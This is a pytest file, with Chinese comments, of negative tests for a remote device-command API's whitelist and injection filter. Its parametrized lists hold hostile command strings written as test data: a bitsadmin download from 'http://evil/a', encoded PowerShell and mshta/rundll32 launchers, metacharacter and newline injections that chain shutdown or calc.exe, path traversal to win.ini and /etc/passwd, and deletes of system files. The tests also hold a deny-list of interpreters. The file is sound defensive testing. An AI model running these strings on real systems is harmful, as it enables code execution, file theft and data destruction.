"""第八阶段命令安全边界：真实 HTTP 负面测试。

覆盖四类绕过：通用解释器执行脚本、参数绕过、命令注入、路径穿越与危险参数。
全部走真实 HTTP 接口（真实 PostgreSQL），并校验接口自报的执行器状态。
"""

import pytest


def _pair(user) -> dict:
    res = user["client"].post("/api/v1/devices/pair-code", headers=user["w"])
    assert res.status_code == 200, res.text
    return res.json()


def _register(client, code: str, capabilities: list[str] | None = None) -> dict:
    res = client.post(
        "/api/v1/agent/register",
        json={
            "code": code,
            "name": "命令策略测试机",
            "platform": "windows",
            "agent_version": "0.2.0",
            "capabilities": capabilities or ["env", "read_file", "list_dir", "command"],
        },
    )
    assert res.status_code == 201, res.text
    return res.json()


def _submit(user, device_id: int, command: str):
    return user["client"].post(
        f"/api/v1/devices/{device_id}/tasks",
        json={"kind": "command", "payload": {"command": command}},
        headers=user["w"],
    )


def _danger_device(client, user) -> dict:
    return _register(client, _pair(user)["code"],
                     capabilities=["command", "dangerous_command"])


# ---------------- 1. 通用解释器：不能借参数执行任意脚本 ----------------

@pytest.mark.parametrize(
    "command",
    [
        'powershell -c "Get-Process"',
        "powershell -enc ZQBjAGgAbwA=",
        "cmd /c dir",
        "cmd /k whoami",
        "wmic process call create calc.exe",
        "python -c \"import os; os.system('calc')\"",
        "mshta javascript:alert(1)",
        "rundll32.exe shell32.dll,ShellExec_RunDLL calc",
        "cscript //nologo evil.vbs",
        "bitsadmin /transfer x http://evil/a",
    ],
)
def test_generic_interpreters_are_not_whitelisted(client, user_factory, command):
    """即使设备声明了 dangerous_command，也不能下发通用解释器或脚本宿主。"""
    user = user_factory()
    device = _danger_device(client, user)
    res = _submit(user, device["device_id"], command)
    assert res.status_code == 422, res.text
    # 拒绝理由可能是"命令不在白名单"也可能是"含元字符"，但必须是 422 且不下发
    detail = res.json()["detail"]
    assert "白名单" in detail or "命令不允许包含" in detail, detail


def test_removed_commands_are_really_out_of_catalog():
    from app import devices as svc

    for name in ("powershell", "cmd", "wmic", "python", "mshta", "rundll32", "net", "reg",
                 "format", "diskpart", "schtasks", "bcdedit", "netsh"):
        assert name not in svc.COMMAND_CATALOG, f"{name} 不应再出现在白名单"


# ---------------- 2. 参数绕过：个数与格式逐项受限 ----------------

@pytest.mark.parametrize(
    "command",
    [
        "tasklist /fo xml",
        "tasklist /v",
        "ipconfig /release",
        "ipconfig /flushdns",
        "ipconfig /all /all",
        "whoami /priv",
        "dir C:\\tmp extra",
        "shutdown /r",
        "shutdown /s /t 999999",
        "shutdown /a",
        "taskkill /pid abc",
        "taskkill /pid 1 /im calc.exe",
        "sc delete spooler",
        "sc query spooler extra",
    ],
)
def test_parameter_bypass_is_rejected(client, user_factory, command):
    user = user_factory()
    device = _danger_device(client, user)
    res = _submit(user, device["device_id"], command)
    assert res.status_code == 422, (command, res.text)


# ---------------- 3. 命令注入：元字符、换行、变量展开 ----------------

@pytest.mark.parametrize(
    "command",
    [
        "dir C:\\tmp & calc.exe",
        "dir C:\\tmp && calc.exe",
        "dir C:\\tmp | more",
        "dir C:\\tmp > C:\\out.txt",
        "dir C:\\tmp < C:\\in.txt",
        "whoami ; shutdown /s",
        "whoami ^& calc",
        "dir %USERPROFILE%",
        "dir $env:TEMP",
        "dir C:\\tmp `calc`",
        "whoami\nshutdown /s /t 0",
        "whoami\r\nshutdown /s /t 0",
    ],
)
def test_command_injection_is_rejected(client, user_factory, command):
    user = user_factory()
    device = _danger_device(client, user)
    res = _submit(user, device["device_id"], command)
    assert res.status_code == 422, (command, res.text)


# ---------------- 4. 路径穿越、UNC、通配符 ----------------

@pytest.mark.parametrize(
    "command",
    [
        "dir C:\\tmp\\..\\..\\Windows",
        "type C:\\..\\Windows\\win.ini",
        "type ..\\..\\etc\\passwd",
        "dir \\\\server\\share",
        "del C:\\tmp\\..\\Windows\\System32\\x.dll",
        "del C:\\tmp\\*.txt",
        "del C:\\tmp\\a.txt C:\\tmp\\b.txt",
        "rmdir C:\\ ..\\",
        "type C:/Windows/win.ini",
    ],
)
def test_path_traversal_and_wildcards_are_rejected(client, user_factory, command):
    user = user_factory()
    device = _danger_device(client, user)
    res = _submit(user, device["device_id"], command)
    assert res.status_code == 422, (command, res.text)


def test_destructive_command_cannot_target_system_directories(client, user_factory):
    """破坏性命令即使参数格式合法，也不能作用于系统目录或整个盘。"""
    user = user_factory()
    device = _danger_device(client, user)
    for bad in ['del "C:\\Windows\\System32\\drivers\\etc\\hosts"',
                "del C:\\",
                'rmdir "C:\\Program Files\\SomeApp" /s /q',
                'del "C:\\ProgramData\\x.dat"']:
        res = _submit(user, device["device_id"], bad)
        assert res.status_code == 422, (bad, res.text)
        assert "系统目录" in res.json()["detail"], (bad, res.text)


# ---------------- 5. 严格白名单仍然可用 ----------------

def test_strict_whitelist_still_allows_documented_commands(client, user_factory):
    """收紧之后，文档里写明的合法动作用法必须仍然可用。"""
    user = user_factory()
    device = _danger_device(client, user)
    ok_cases = {
        "whoami": "write",
        "dir C:\\tmp": "write",
        "tasklist /fo csv": "write",
        "ipconfig /all": "write",
        "shutdown /s /t 60": "destructive",
        "taskkill /pid 1234 /f": "destructive",
        "sc query spooler": "destructive",
        'del "C:\\tmp\\p8.txt"': "destructive",
        'rmdir "C:\\tmp\\junk" /s /q': "destructive",
    }
    for command, risk in ok_cases.items():
        res = _submit(user, device["device_id"], command)
        assert res.status_code == 201, (command, res.text)
        body = res.json()
        assert body["risk"] == risk, (command, body)
        assert body["status"] == "pending_approval", (command, body)


@pytest.mark.parametrize("command", ["shutdown /s /t 60", "taskkill /pid 1234 /f",
                                     "sc stop spooler", 'del "C:\\tmp\\a.txt"'])
def test_dangerous_command_requires_device_capability(client, user_factory, command):
    """危险命令逐项都要求设备声明 dangerous_command，不能靠 confirm=true 顶上。"""
    user = user_factory()
    plain = _register(client, _pair(user)["code"], capabilities=["command"])
    res = _submit(user, plain["device_id"], command)
    assert res.status_code == 422, res.text
    assert "dangerous_command" in res.json()["detail"]


def test_whitelisted_read_command_is_approved_only_by_user(client, user_factory):
    """白名单里的只读命令也必须用户点批准才下发；未批准前设备领不到。"""
    user = user_factory()
    device = _register(client, _pair(user)["code"], capabilities=["command"])
    task = _submit(user, device["device_id"], "whoami").json()
    assert task["status"] == "pending_approval" and task["risk"] == "write"
    claim = client.post("/api/v1/agent/claim",
                        headers={"Authorization": f"Bearer {device['device_token']}"}).json()["task"]
    if claim is not None:
        assert claim["task_uid"] != task["task_uid"]
    approved = user["client"].post(f"/api/v1/devices/tasks/{task['task_uid']}/approve",
                                   json={"note": "允许查询"}, headers=user["w"])
    assert approved.status_code == 200 and approved.json()["status"] == "queued"


# ---------------- 6. 云端协议状态如实自报 ----------------

def test_api_reports_bridge_not_implemented(client, user_factory):
    """接口必须自报"云端协议就绪、Windows Bridge 未接入、不能控制电脑"，不得含糊。"""
    user = user_factory()
    body = user["client"].get("/api/v1/devices").json()
    executor = body["executor"]
    assert executor["cloud_protocol"] == "ready"
    assert executor["windows_bridge"] == "not_implemented"
    assert executor["can_control_computer"] is False
    assert "不能远程控制电脑" in executor["explain"]

    policy = body["command_policy"]
    for name in ("powershell", "cmd", "wmic", "python"):
        assert name not in policy["catalog"], policy["catalog"]
    assert policy["catalog"]["whoami"]["tier"] == "read"
    assert policy["catalog"]["del"]["tier"] == "dangerous"
    assert policy["dangerous_capability"] == "dangerous_command"
    assert set("|&;<>^%`$") <= set(policy["forbidden_chars"])


def test_device_online_does_not_mean_executor_ready(client, user_factory):
    """设备心跳在线 ≠ 能执行任务：协议里没有执行器状态，只有云端链路。"""
    user = user_factory()
    device = _register(client, _pair(user)["code"])
    hid = {"Authorization": f"Bearer {device['device_token']}"}
    assert client.post("/api/v1/agent/heartbeat", headers=hid).status_code == 200
    listed = user["client"].get("/api/v1/devices").json()
    assert listed["devices"][0]["online"] is True
    assert listed["executor"]["can_control_computer"] is False
